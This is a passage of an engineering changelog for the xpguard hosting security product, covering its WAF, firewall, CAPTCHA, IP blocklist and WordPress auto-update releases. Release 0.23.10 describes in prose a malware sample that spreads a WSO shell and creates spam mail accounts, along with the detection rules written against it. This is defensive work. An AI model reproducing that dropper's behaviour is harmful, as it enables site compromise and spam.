  - **Rollback**: `backup-0.23.26`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.

- **Release 0.23.26: automatic updates of vulnerable WordPress that work;
  bulk updates** (2026-10-26).
  - Checked on business200 websoulhost (auto update on, CVSS above 6,
    7 days): 1,567 of 1,620 sites outdated and almost nothing updated.
    Many new vulnerabilities have no CVSS score in WPVulnerability (0):
    never "above 6". A critical one waited 7 days (attacks start within
    hours). Core was never updated (WP2Shell). The CMS check ran every
    3 days at night only.
  - `autoUpdateDue` (cms/vulns.go): a vulnerability without a score counts;
    CVSS >= 9 (`autoUpdateNowCVSS`) skips the waiting days; otherwise the
    settings as before. Core: `wp core update --minor` (the branch's
    security release) when core has known vulnerabilities and a newer
    release exists. `UpdateArgs`: a plugin or theme a whole major version
    behind goes to the highest fixed release of its own branch
    (`--version=`) when every hole is fixed there, else the newest.
    "WordPress is up to date" counts as no update. wp-cli also takes
    `--minor` and `--all`.
  - `VulnPass` (cms/cms.go): every 20 hours between full scans, each stored
    WordPress site's plugins, themes and version are re-read, looked up and
    the automatic updates applied (`refresh`); core file and database
    results of the last full scan stay. Not during a scan.
  - Bulk update (cms/bulk.go, agent `cms.bulk_update`, admin): the
    selected sites, one account's (`account`, also a cms.sites filter) or
    all; mode "vulnerable" (what has a known hole, core to its security
    release) or "outdated" (`plugin/theme update --all`, `core update
    --minor`). In the background, one at a time, progress in
    `cms.status.bulk`; no scan meanwhile. "Never patched automatically"
    accounts are left out unless selected one by one. CMS Threat Alerts:
    risk and account filters, checkboxes, the bulk bar with progress.
  - Seen on the way: `/home/nutrishoppk/Old-files hmy` has `worksec.php` in
    42 WordPress core folders (core check "unknown"), with no scanner
    finding. See 0.23.27.
  - Tests: cms `TestAutoUpdateDue`, `TestVulnPass`, `TestBulkUpdate`.
  - **Rollback**: `backup-0.23.25`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.

- **Release 0.23.25: shared egress networks stay off the fleet IPDB**
  (2026-10-25, owner's decision). One iCloud Private Relay or Meta address
  carries thousands of people; one person's mistakes (0.23.24's false
  bans of 104.29.x) put it on every server's list, and every Safari
  visitor met the CAPTCHA everywhere.
  - `ipdb/shared.ts` (`SharedEgress`): Apple's published relay ranges
    (`mask-api.icloud.com/egress-ip-ranges.csv`, downloaded daily by
    `refreshRelay`, kept in table `ipdb_relay`, migration 032; a download
    under 1,000 ranges or a failed one keeps the saved list) and Meta's
    networks (`META_RANGES`: 57.141.0.0/16, 2a03:2880::/29). `doRebuild`
    leaves entries inside them out of the distributed list unless the
    operator listed them by hand. Cloudflare's own ranges are not taken
    whole: WARP, a free VPN, shares them and stays listable. Check IP shows
    `shared`. Bans on the server itself are unchanged.
  - The CAPTCHA's `SHARED_EGRESS` (allowances, same network) is unchanged.
  - The portal must reach mask-api.icloud.com (until then only Meta's
    ranges are left out; the log says "private relay list download failed").
  - Tests: `ipdb-shared.test.ts`.
  - **Rollback**: `backup-0.23.24` (the `ipdb_relay` table stays, unused);
    agents unchanged.

- **Release 0.23.24: the WordPress admin folder is no login page; login
  attack mode from 2 addresses** (2026-10-25).
  - Owner's test 07:58-08:02 PKT on primescopeusa.com (business200
    websoulhost) through Firefox's VPN: 10 failed logins from
    63.245.217.85 (banned at the 10th), then the VPN moved to
    63.245.217.24 for 5 more; no CAPTCHA. Site attack mode needed 3
    addresses; the 3-failures suspect list only reaches the WAF at the
    10-minute refresh (a reload restarts LiteSpeed, so it stays so).
    `loginAttackAddrs` is 2 now (still 10 failed logins in 15 minutes).
  - Found on the same server: business200 lists `/wp-admin` as a
    protected login URL. Rule 7700405 counted every POST of a logged-in
    admin's screens (`/wp-admin/admin-ajax.php`: heartbeat, autosave,
    200 answers) as a failed login: primescopeusa.com's own admin on
    iCloud Private Relay (104.29.x) was banned again and again ("10 failed
    protected URL logins"), refused by the CAPTCHA ("attacked after solving
    the CAPTCHA and stays banned") and the site went into login attack mode
    from its admin's heartbeats; fleet reports put those relay addresses on
    the IPDB. `waf.LoginPages` drops `/wp-admin` (and below) from the
    protected URLs in `Render` (counter 7700405, gates, the IPDB POST
    exemption) and `siteLoginURLs` uses it. wp-login.php keeps its own rule.
  - Tests: waf `TestWPAdminIsNoLoginPage`, core `TestLoginAttackSites`
    (two VPN addresses).
  - Relay addresses listed on the IPDB from those false bans: see 0.23.25.
  - **Rollback**: `backup-0.23.23`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.

- **Release 0.23.23: VPN and cloud visitors can solve the CAPTCHA**
  (2026-10-25). Through Firefox's built-in VPN the owner reached the
  hostname page and got "This check cannot be completed from a hosting or
  cloud network". The VPN reaches the website over IPv4 (45.58.241.39)
  and the portal over IPv6, both cloud addresses (AbuseIPDB usage type),
  so the 0.23.12 farm rule refused it ("solved from a hosting network for
  another address"); ALTCHA from a hosting address was refused too. Every
  VPN and agent-browser visitor (Muse and the like) was shut out.
  - Both refusals are gone. A check solved from a hosting network (for
    another address, or by ALTCHA; privacy relays still count as people)
    gives a pass of at most `ALTCHA_FALLBACK_MINUTES` (60), recorded as
    "from a hosting network (VPN or cloud): a pass for an hour", and at
    most `HOSTING_PASSES_PER_DAY` (4) such passes per target address a
    day ("hosting-network passes for this address used up today" after
    that). Turnstile solved for its own address is unchanged.
  - What still stops abuse: a pass only lifts the IPDB/redirect (0.23.15,
    no whitelist), the next attack bans the address and ends the pass,
    solving again does not lift that ban (`PassRefused`), the human tick
    for ALTCHA, 3 other addresses an hour per solver, ALTCHA daily limits.
  - Tests: server `captcha.test.ts` "lets VPN and cloud visitors pass for
    a short time…" and "lets a VPN solve for its other address…".
  - **Rollback**: `backup-0.23.22`; agents unchanged (portal only).

- **Release 0.23.22: hostname CAPTCHA "Not Secure" for banned visitors**
  (2026-10-25). After ~10 fake logins through Firefox's VPN the owner was
  banned (WAF ban, threshold 10) and sent to
  `https://business200.websoulhostservers.com/xpguard-check/…&k=fw…`;
  Firefox warned "Not Secure". In Chrome, from the owner's own (not
  banned) address, the same page was fine. A banned address's 80/443
  traffic is redirected by the firewall to the agent's CAPTCHA server,
  and the hostname is on the same address: the agent served the page
  with its self-signed fallback (cPanel keeps the hostname's certificate
  with the service certificates, not in apache_tls). The self-test only
  checked the web server.
  - `CertStore` now tries cPanel's service certificates for a name it has
    no website certificate for (`ServiceCerts`: cpanel.pem, mycpanel.pem
    (+ .key, + .cabundle), exim, dovecot, pure-ftpd; valid now and for the
    name).
  - `CheckOwnTLS` tests the agent's CAPTCHA HTTPS port for the hostname;
    only when it passes does the firewall's redirect (IPDB, bans) use the
    hostname page (`central.hostFW`, `Captcha.HostPage` =
    `hostPageFWURL`); otherwise those visitors go to the portal address.
    Login-page suspects (WAF) are unaffected: their traffic reaches the
    web server.
  - Test button and waf.status show the firewall part (`firewall_ok` /
    `firewall_error`).
  - Tests: captcha `TestHostnameServiceCertificate` (cert + key file,
    combined file, other names, own-port check, self-signed refused); core
    `TestHostnameModeFallsBack` (no firewall redirect to the hostname
    without a valid certificate).
  - **Rollback**: `backup-0.23.21`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.

- **Release 0.23.21: login attack mode holds, and starts within seconds**
  (2026-10-25). The owner set business200 to the hostname CAPTCHA (its
  setting arrived: `central_mode` "hostname") and tried fake logins on
  websoulhost.com through Firefox's built-in VPN: 16 attempts from 4
  addresses (45.58.241.5/.105/.94/.104) in 73 seconds, no CAPTCHA. The
  site had been in login attack mode minutes before, but the mode only
  counted the last 30 minutes (15 failures, 3 addresses): it dropped as
  the earlier attempts aged out, and coming back took the minute check
  plus a reload, after the burst was over. So the hostname page was never
  reached (no gate), which looked like "hostname mode does not work".
  - Now: 10 failed logins from 3 addresses in 15 minutes start it, and it
    holds for an hour after the threshold was last met (`loginAttackHold`,
    `central.attackLast`, in memory). Every failed login read from the
    logs nudges `centralLoop` (`WAF.OnLoginFailed` → `onLoginFailed` →
    `central.kick`), which checks within seconds (at most every 10 s)
    and reloads at once when a site comes under attack.
  - Attack mode never gates `/wp-admin` (business200 lists it in
    `waf.login_urls`): admin-ajax.php and admin-post.php serve every
    visitor's carts, forms and searches.
  - Visibility: waf.status `captcha_hostname` {wanted, url in use, error};
    connector action `captcha.hostcheck` (operator); the CAPTCHA page's
    Test says whether the hostname page is in use now.
  - Tests: core `TestLoginAttackSites` (hold, end of hold, the Firefox
    burst, /wp-admin), `TestFailedLoginKicksCheck`; waf
    `TestFailedLoginNotifies`; race detector on core and waf.
  - **Rollback**: `backup-0.23.20`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.

- **Release 0.23.20: failed logins and CAPTCHA redirects findable in the
  WAF log** (2026-10-25). The owner made 10+ fake logins on
  websoulhost.com, was sent to the CAPTCHA (the site was in login attack
  mode), and found none of it in the WAF log. All 28 attempts were
  recorded (7700401, 45.58.238.97 ×10, 149.143.161.47 ×8, 46.229.243.220
  ×10, category `login`), but the WAF Logs page opens on "Blocked attacks"
  (category `waf`) and searched only there; the CAPTCHA redirect itself
  was never stored (gate rules 7700900-7700919 were skipped).
  - WAF page: a search now looks through all entries ("All events") with a
    label per row (blocked attack, failed login, sent to the CAPTCHA, bot);
    failed logins show "failed login", not "logged"; new view "Sent to the
    CAPTCHA".
  - Agent: a gate redirect is recorded once per address and site in 30
    minutes (`NoteCaptchaSent` returns whether it is the first,
    `captchaLogGap`), category `captcha`, action "Sent to the CAPTCHA"
    (the non-browser 403 keeps its action). Not in the blocked counts,
    never toward a ban. The log handling moved out of the tailLogs closure
    into `Manager.handleEvent` (state in `tailState`) so it can be tested.
  - Test: waf `TestCaptchaRedirectLogged`.
  - **Rollback**: `backup-0.23.19`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.

- **Release 0.23.19: the CAPTCHA on the server hostname (no port)**
  (2026-10-25). The owner finds site mode's port 7743 useless (networks,
  VPNs and Cloudflare refuse it) and websites' own addresses unreliable
  (caches, proxies). Third place for the check, per server (CAPTCHA page »
  Where the check opens » "Server hostname (no port)", config
  `hostname_servers`, mode `hostname`):
  - The agent writes a static page to the hostname's document root
    (`/var/www/html/xpguard-check/index.html`, captcha/hostpage.go). The
    WAF sends suspects to `https://<hostname>/xpguard-check/?s=…&ip=…&h=…&u=…`
    (rule redirect when `Central.HostPage` is set; rule 7700068 turns the
    engine off for that path on the hostname); the firewall's own redirect
    (IPDB, bans) too, and the agent's CAPTCHA server serves the page itself
    for those visitors (their connections to the hostname come to it).
  - The page frames the portal's check with the link's parameters plus
    `fh=1`. The portal allows only `https://<hostname from the server's
    record>` to frame it (frame-ancestors), passes the address through the
    pass list (`captcha.pass`, like the portal address), records via
    `hostname`, and tells the page (`postMessage({xg:'passed'})` to that
    origin only, `leave()` in page.ts); the page sends the visitor to
    `https://<site><page>` built from its own link (site name and path
    checked), never from the message.
  - **Self-test** (`CheckHostPage`): the hostname resolves to this server,
    port 443 of this machine answers with a certificate valid for the
    hostname, and the page is ours. Every 10 minutes and when the portal
    pushes the setting (`syncHostPage`); only while it passes does the WAF
    use the hostname page, otherwise the portal address (never a broken
    page). Another place chosen removes the page.
  - **Test button** (owner's request): CAPTCHA page » each server » "Test
    hostname" (`POST /api/captcha/hostname-test` → agent
    `captcha.hostcheck`) sets the page up and tests it, shows the error or
    a "Preview the check there" link (`preview=1` framed by the hostname:
    the check works, no one passes).
  - Tests: agent `TestHostPage`, `TestCheckHostPage` (TLS, wrong name,
    wrong page, DNS elsewhere, 404), `TestHostPageForFirewallVisitors`,
    `TestHostPageFixture` (server/test/fixtures/hostpage.html must equal
    the agent's page; `XG_UPDATE_FIXTURES=1` rewrites it),
    `TestHostPageRedirect`, `TestHostPageOnApache`,
    `TestHostnameModeFallsBack`; server captcha "opens on the server
    hostname…", browser "hostname mode: the check on the server hostname,
    then back to the website" (preview and a real pass with the fixture).
  - Not tested here: LiteSpeed and a real cPanel hostname certificate
    (no LiteSpeed or public certificate in the container). Use "Test
    hostname" on one server first.
  - **Rollback**: `backup-0.23.18`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`
    (choose the portal address again first; the static page is removed by
    0.23.19 agents when another place is chosen).

- **Release 0.23.18: where a site-mode check was solved** (2026-10-25).
  The owner saw the servers set to "the website's own address" send
  visitors to the CAPTCHA domain (recaptcha.world). That is the 0.23.11
  design: the WAF sends a site-mode suspect to the portal's page with
  `g=<port>`, which loads `https://<site>:7743/.xpguard/ping.gif` and goes
  on to the gate on the website within 3 seconds, or shows the check on
  the portal when the port does not answer (a website behind Cloudflare, a
  VPN or office network that only opens 80 and 443: the owner tested
  through Browsec all day). The first hop is always the portal ("One
  moment…"). Nothing recorded which way visitors went (gate events are
  not stored, the portal did not tell), so it could not be checked.
  - Now `probePage` adds `pf=t` (no answer in 3 s) or `pf=e` (refused or a
    certificate error) to the fallback; `captcha_events.via` (migration
    031) records `site` (solved in the frame on the website),
    `port-timeout`, `port-refused`, or '' (portal mode). Shown under each
    row of CAPTCHA page » Recent checks; the connector's `captcha_events`
    returns `via` and `where_solved` (per server).
  - Read `where_solved` after a day: mostly `site` = working, the owner's
    fallbacks were the VPN; mostly `port-refused` on a server = its port
    7743 is blocked (host firewall, provider firewall) or the sites are
    behind Cloudflare; `port-timeout` = dropped packets or a slow handshake
    (consider a longer probe).
  - Tests: server captcha (pf links, via recorded), browser "site mode goes
    to the website when its port answers, and records why it did not".
  - **Rollback**: `backup-0.23.17` (the `via` column stays, unused).

- **Release 0.23.17: login attacks from many addresses** (2026-10-25).
  The owner tried 10+ fake WordPress logins on websoulhost.com
  (business200) from Browsec VPN and was never blocked. The logs: 22
  failed logins in 3 minutes, all counted (7700401), but from 6 addresses
  (the VPN changed address every 1-7 attempts: 45.58.242.100,
  45.58.242.10, 45.58.238.93, 45.58.238.19, 149.143.161.99,
  149.143.161.22). The only defence was per address: the WAF bans after
  `waf.bf_threshold` (10) failed logins in `bf_window_minutes` (10), and
  failed logins (action "Logged", rule count) never made an address a
  CAPTCHA suspect (suspects needed 3 refused requests). Botnets rotate the
  same way: business200 had 275 failed logins in 17 minutes, nearly all
  from different addresses.
  - **Site attack mode**: a website with 15+ failed logins (7700401
    WordPress, 7700405 protected URLs; not XML-RPC) from 3+ addresses in
    30 minutes (`loginAttackSites`, core/central.go) gets `Central.Sites`:
    rule 7700067 (`SERVER_NAME` of the site + its login page) marks every
    visitor a suspect, so the central gate sends each browser to the
    CAPTCHA and refuses scripts (403), whatever the address. Gated pages
    (`siteLoginURLs`): the WordPress login and protected URLs, not
    xmlrpc.php or the Joomla/OpenCart admin scripts. Not with the CAPTCHA
    for everyone (`All`). It ends 30 minutes after the attack stops.
    `centralLoop` checks every minute and reloads at once when a site comes
    under attack (`CentralSitesAdded`, file `captcha-sites.txt`); the full
    suspects refresh stays every 10 minutes. The WAF page shows the sites
    (waf.status `login_attack_sites`).
  - **Suspects**: an address with 3 failed logins in the last hour gets the
    CAPTCHA on its next login page visit (refreshed every 10 minutes); the
    ban at 10 stays.
  - Connector `get_settings` returned the agent's whole answer, whose user
    list filled the 60,000-character limit before the settings on big
    servers: it now returns only `settings` and `apply`.
  - Tests: waf `TestSiteAttackRule`, `TestSiteAttackOnApache` (real Apache:
    the attacked site's login page redirects a non-suspect browser and
    refuses a script, its other pages, other sites and a look-alike name do
    not; a pass and the attack's end open it); core `TestLoginAttackSites`
    (the owner's VPN pattern, a single address, a few people mistyping,
    www/port names, XML-RPC and old events, the 3-failure suspects).
  - **Rollback**: `backup-0.23.16`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.

- **Release 0.23.16: the CAPTCHA at once when an address is listed
  during a visit** (2026-10-25). The owner tested from a Browsec VPN
  address (37.203.35.18) on yamalcustompackaging.co.uk (business200):
  `/wp-admin.php` 7 times got WAF 403s (7700311 fake core file, a
  scanner-only rule: right; the real path is `/wp-admin/`), those 403s
  went to the portal as probe reports (`IPDBProbeReports`, 3 list an
  address), the portal listed it and pushed the list (minutes later),
  and then the page would not load for a while before the CAPTCHA came.
  - **Cause**: the browser's keep-alive connection to 443 was opened
    before the listing. The nat redirect only sees new connections, and
    the input chain dropped that connection's packets silently: the page
    hung until the browser gave up on it.
  - **Fix**: before the IPDB and ban drops, web connections (80, 443) of
    listed (not passed) or banned addresses are reset when the CAPTCHA
    redirect is on (`reject with tcp reset` / `REJECT --reject-with
    tcp-reset`, comments xg-ipdb / xg-tempban). The browser reconnects at
    once and the new connection is redirected to the CAPTCHA. New
    connections never reach these rules (their port is the CAPTCHA port
    after the redirect).
  - Test: `TestListedVisitorKeepAliveIsReset` (both kernels, a network
    namespace, `XG_DESTRUCTIVE_TESTS=1`): an open connection after the
    listing was "hung" before the fix, now reset within the second and
    the next connection gets the CAPTCHA; render checks in
    `TestCaptchaPassRendersIPDBOnly`.
  - The listing delay itself (WAF reports → portal sync → list push,
    up to ~10-15 minutes) stays: until then the address is not blocked
    (only the probed URL got 403).
  - **Rollback**: `backup-0.23.15`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.

- **Release 0.23.15: a solved CAPTCHA is no longer a whitelist**
  (2026-10-25). The owner asked whether one solved check gives an
  attacker on a shared server a free pass, and for how long. It did:
  - **Server**: `CaptchaSolved` stored a `tempallow` (default 12 h, up to
    7 days), which the kernel accepts first (`@tempallow accept`): every
    port open (port filter skipped), no DoS limit, and `AutoBan` skipped
    allowed addresses, so no new ban (brute force on SSH/mail/wp-login,
    WAF bans) and no IPDB report for that time.
  - **Portal**: `ipdb_cleared` kept a solved address off the fleet's IPDB
    for 30 days; for feed entries even when servers reported new attacks.
  - **Now**: a new kind `captchapass` (firewall.go `KindCaptchaPass`,
    kernel sets `cpass4/6`, ipset `xg_cpass4/6`). It only skips the IPDB
    drop (`ip saddr != @cpass4 ip saddr @ipdb4 ... drop_ipdb`) and the
    IPDB redirect (ban redirects come first); no accept. At most a day
    (`MaxCaptchaPass`; portal `MAX_PASS_MINUTES`, the 3 and 7 day choices
    are gone and longer saved values read as a day). `AutoBan` and the DoS
    ban sync end the pass (`endPass`) and mark the ban
    " (after a solved CAPTCHA)"; such a ban is not lifted by solving again
    (`PassRefused`: also in `captcha.pass` and `captcha.ticket`, so the
    portal records "server refused: … attacked after solving the
    CAPTCHA …"). The IPDB report of such a ban goes to the portal (passes
    are not in the report skip list). Passes still exempt the WAF's IPDB
    POST block and the login-page suspects list (rbl.go, central.go), so
    the person can post forms; other WAF rules apply. Old `tempallow`
    rows with comment "solved CAPTCHA" become passes of at most a day at
    start (`passesFromTempAllows`). Firewall » Temporary allow has "View
    CAPTCHA passes"; Check IP shows CAPTCHA-PASS.
  - Portal `CLEARED_DAYS` = 1, and a new report ends the clearing for
    every source (feeds too).
  - **ALTCHA tick from the logs**: 17 "box not ticked by a person" in 12 h,
    nearly all iCloud Private Relay visitors (87.81.x / 2606:54c1::,
    Safari) who passed on the second try 30-60 s later. Not reproduced
    (no WebKit in the container). The page now also counts presses
    (pointerdown/mousedown), touchend and a pointerup/touchend on the box
    as the tick, measures from the box appearing (at least 0.5 s, at most
    2 h), and the refusal reason carries the signals ("tick no after …
    ms, moves …, presses …, touch …, keys …"): read them in the reports
    if visitors still fail. Also fixed on the way: a function named
    `tick` clashed with the page's timer variable.
  - Tests: firewall `TestCaptchaPassRendersIPDBOnly` (nft and iptables
    rules), `TestCaptchaPassEndsOnNewBan` (both kernels),
    `TestOldCaptchaTempAllowsBecomePasses`; core
    `TestCentralCaptchaAgent` (refused pass); server ipdb-trust "clears a
    solved address for a day at most…", captcha "lets a solved check count
    for a day at most…", humanTick cases; browser "ALTCHA passes a single
    tap on a phone". `TestCaptchaSolvedWithoutRebuild` and
    `TestWhitelistReplacesTempAllow` now expect CAPTCHA-PASS.
  - **Rollback**: `backup-0.23.14`. Portal: the update command with
    `--branch backup-0.23.14`. Agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`
    (an older agent ignores `captchapass` rows; they expire within a day).

- **Release 0.23.14: the ALTCHA box glows until it is ticked**
  (2026-10-24). The owner asked for a soft shine so visitors see the box:
  a pulsing blue glow on its sides (`xglow`) and a light sweep across it
  (`xsheen`, an overlay with `pointer-events:none`, so clicks reach the
  box). Only while `data-state=unverified`; it stops once ticked. Reduced
  motion: a still glow. All three looks (classic, minimal, midnight). The
  real-browser test still passes (a real click ticks it). Rollback:
  `backup-0.23.13` (portal only; agents unchanged apart from the version).

- **Release 0.23.13: ALTCHA ticked by a person; IPDB CAPTCHA in the
  CAPTCHA page; agent updates and "80" checksums** (2026-10-24).
  - **ALTCHA no longer solves by itself**: the widget had `auto="onload"`,
    so the check passed within a second with nobody there. Now the visitor
    ticks the box; the page sends what the tick looked like (`hu`: a trusted
    click, time from page load, pointer moves, touch, keys) and the portal's
    `humanTick` refuses a check without a trusted click after at least
    0.7 s and a pointer move, a touch or a key (reason "box not ticked by a
    person"; the visitor sees "Please tick the box yourself" and Try again).
    A scripted browser can forge these signals: it only raises the bar; the
    proof of work, the hosting/other-address checks and the limits stay the
    real defence. Tests: `humanTick` cases in captcha.test.ts and
    `altcha-browser.test.ts` (real Chromium: no pass without a tick, a real
    click passes, a script `.click()` is refused; skipped without
    Playwright).
  - **IPDB / firewall CAPTCHA in the reports**: the agent marks visitors the
    firewall redirected (IPDB, bans) with `k=fw` (portal redirect and the
    site-mode frame; not the login gate). The portal records them as
    `captcha_events.source = 'firewall'` (migration 030; '' = login
    pages). CAPTCHA page » Recent checks has a "Sent by" filter (IPDB and
    firewall / Login pages) and a label under each website; the connector's
    `captcha_events` takes `source`. `k` is only a label: a visitor setting
    it changes no decision. Agents before 0.23.13 do not send it (their
    IPDB visitors show as login pages until they update).
  - **IPDB CAPTCHA for all servers**: CAPTCHA page » "IPDB and firewall
    visitors": each server's own setting (default, nothing pushed) / show
    the check on all servers / block only on all servers. Sent with
    `captcha.central` and `/api/agent/captcha/config` as `ipdb_captcha`;
    the agent then sets `ipdb.captcha` (central.go). With "all servers" a
    change of the per-server toggle (Firewall » CAPTCHA) is overwritten on
    the next CAPTCHA save.
  - **IPDB live list wording**: every row says BLOCKED; web connections
    redirected to the check also say "CAPTCHA offered". Those are visitors
    on ports 80/443; bots almost never load the page, so most never see a
    check. Mail, SSH and other ports are dropped.
  - **Agent update broken by a checksum starting "80"**: @fastify/compress
    takes a body whose first bytes look like zlib (e.g. "80", "XG", "H,")
    or gzip for already compressed, sends it as it is, yet labels it gzip.
    The streamed `.sha256` of a release starting "80" (1 in 256 releases)
    made every agent update fail ("gzip: invalid header"); this release's
    build hit it in `agent-update.test.ts`. Checksums are now sent whole
    (short, never compressed), and any string/Buffer answer starting like
    that is sent uncompressed (`looksCompressed`, app.ts onSend). Test:
    api.test.ts "sends checksums that start like zlib data readable".
  - Compared with cPGuard's IPDB article (information only, own code):
    fleet reports + AbuseIPDB + feeds, scored by reporters/reports and
    expiring (theirs: a cloud advisor every 2 h; ours rebuilt within
    minutes); trusted services and the fleet's own addresses never listed;
    ipset/nft drops; optional kernel log; Check IP (fw.check / IPDB page);
    an ignore list that survives reloads; IPDB CAPTCHA (theirs removes the
    address from the block; ours lets it in for the set time and keeps a
    solved address off the list for a while, `ipdb_cleared`: 30 days
    until 0.23.15, now a day at most, see 0.23.15).
  - **Rollback**: `backup-0.23.12`. Portal: the update command with
    `--branch backup-0.23.12` (the `source` column stays, unused). Agents:
    `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.

- **Release 0.23.12: CAPTCHA report review (24 h of 2026-10-24)**.
  `captcha_events`: 1,318 passed, 582 rejected, 75 failed.
  - **iCloud Private Relay visitors refused**: on 14 websites (schooltrack.pk,
    dubaiprofixer.com, mhsdigitals.com, primescopeusa.com, mus1i.com,
    cartogeek.com, …) the website saw 87.81.x or 104.29.x and the ALTCHA
    check was solved from Apple's 2606:54c1::/32; refused, then often
    passed with Turnstile from the person's own address. The ALTCHA
    fallback refused "hosting" addresses (AbuseIPDB calls the relays data
    centres). Privacy relays (`egressNetwork`) skip that check now, and
    87.81.0.0/16 joins the relay networks (portal `SHARED_EGRESS` and
    agent `waf.SharedEgressRanges`, which exempts them from IPDB POST
    blocks): an inference from this log (whois is not reachable from the
    container).
  - **CAPTCHA farm**: glasgowfitness.com's 23.82.99.148 (a proxy address)
    passed Turnstile every few minutes, solved from DigitalOcean and
    hosting addresses (134.199.132.123, 38.57.2.171, 23.80.89.36). A check
    solved from a hosting network for another address is refused now (both
    checks; relays excepted). (0.23.23: allowed again, for a 1-hour pass
    and 4 a day per address; the refusal shut out VPN visitors.)
  - **Why a check was refused**: new column `captcha_events.reason`
    (migration 029): strict setting, too many other addresses, ALTCHA daily
    limit / other network / hosting network, solved from a hosting network
    for another address, wrong answer, website server offline, and "server
    refused: <the agent's error>". Shown in Overview » CAPTCHA Page
    (Recent checks) and in the connector's `captcha_events` (`reasons`).
    algoking.pk (server1) refused 84.54.71.38's solved Turnstile check 16
    times in an hour: the agent's error was not visible before; read the
    reason after the update.
  - **Correct refusals seen**: AWS addresses (52.34.76.65, 54.70.53.60,
    54.71.187.124) on dozens of `030088xxx.xyz` sites; 198.23.158.93 and
    146.70.186.158 solved by their /24 neighbours (hosting).
  - Tests: server "lets privacy relays use ALTCHA, and refuses data
    centres solving for other addresses", the hosting test records its
    reason; agent `TestSharedEgressCoversRelays`.
  - **Rollback**: `backup-0.23.11`. Portal: the update command with
    `--branch backup-0.23.11` (the `reason` column stays, unused).
    Agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.

- **Release 0.23.11: site-mode CAPTCHA out of reach; relay solvers**
  (2026-10-24). roxannebradley's owner (posts made by Meta's Muse agent)
  was blocked again: on roxannebradley.online the Muse browser was sent to
  `https://roxannebradley.online:7743/.xpguard/gate` and got "refused to
  connect"; on roxannebradley.org the ALTCHA check opened for 87.81.x was
  solved from 104.29.x (Cloudflare relay: iCloud Private Relay / WARP) and
  refused (2 on 10-24, 4 on 10-22).
  - **CAPTCHA port out of reach**: site mode sent suspects straight to
    the server's CAPTCHA port. A website behind Cloudflare (only 80/443
    and a few ports are proxied), agents' cloud browsers and office
    networks that only open 80 and 443 never reach it. The WAF now sends
    them to the portal's page with `g=<port>` (`rules.go`); the page
    (`probePage`) loads `https://<site>:<port>/.xpguard/ping.gif` (new on
    the agent's CAPTCHA server) and goes on to the gate there within 3
    seconds (pass cookie, no reload), or shows the check itself, which
    lets the address in through the pass list like portal mode (site-mode
    rules accept the pass list as well as the cookie). Only for a site the
    server confirmed (captcha.host); CSP `img-src` is that address only.
    Tests: `TestCentralSiteMode` (also on Apache: a pass-listed address
    gets in without a cookie), `TestSiteMode` (ping), server "goes to the
    CAPTCHA port only when the browser reaches it". Mixed versions: a new
    agent with an old portal shows the check on the portal (works); an old
    agent with a new portal is unchanged.
  - **Relay solvers**: the "solved for another address" allowance (3 an
    hour) was per solving address; on a shared relay address (104.28.0.0/15
    and the IPv6 relay ranges, Meta) strangers used it up. Solving from a
    shared egress network for an address outside it is now counted per
    website (`allowOtherAddress(…, host)`).
  - **Not verified from the container**: the owner of 87.81.0.0/16 (RIPE
    RDAP, ipinfo and Apple's Private Relay egress list are not reachable
    here). If the portal's CAPTCHA setting "strict" (`strict_ip`) is on, a
    same-family other address is still refused by design.
  - **Rollback**: `backup-0.23.10`. Portal: the update command with
    `--branch backup-0.23.10`. Agents:
    `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.

- **Release 0.23.10: files another product quarantined that we did not**
  (2026-10-24). The owner sent 51 files from a competitor's quarantine
  (kept in the session's scratchpad only, never committed). Each was
  compared with the official WordPress releases 6.0-7.1.3 (git mirror on
  GitHub; wordpress.org is not reachable from the container) and read:
  - **1 real malware, missed by our rules**: a hex-named file without an
    extension in `wp-content/uploads/`, starting with
    `<!-- https://t.me/… -->` then goto-flattened PHP with every string
    escaped and no eval: it fetches a WSO shell, an uploader, a mailer and
    a deface page from a web address into every site of the account and
    creates mail accounts for spam in every domain (writes
    `~/etc/<domain>/shadow` with `$6$` hashes and the dovecot mailbox
    folders). New behaviour rules on the source and its decoded literals
    (`kitBehaviour`, `escapedLiterals`): `PHP.Spam.MailAccountCreator`
    (writes a per-domain `etc/<domain>/shadow` next to mailbox folders)
    and `PHP.Dropper.RemoteSpreader` (escaped strings: a .txt/.php
    payload URL fetched and written into site folders it walks). A file
    without an extension is read as PHP when an HTML comment comes before
    `<?php` (`startsLikeScript`). Test `TestFleetMassMailKit` (inert
    fixtures, clean controls); 0 hits on WordPress 7.1.3, composer.phar
    and wp-cli.phar (about 7,000 files).
  - **31 corrupted WordPress core files** (`wp-includes/php-ai-client/…`,
    REST controllers, interactivity processor): no risky code; each is a
    block of another file's bytes or NUL bytes followed by the official
    file (several exactly twice the official size): a broken disk write
    or update. Not malware; WordPress's core check (CMS) and a core
    reinstall repair them; quarantining does not.
  - **13 translation files** (`classified-listing-*.l10n.php`): the PHP
    translation format of WordPress 6.5+ (NUL separates plural forms;
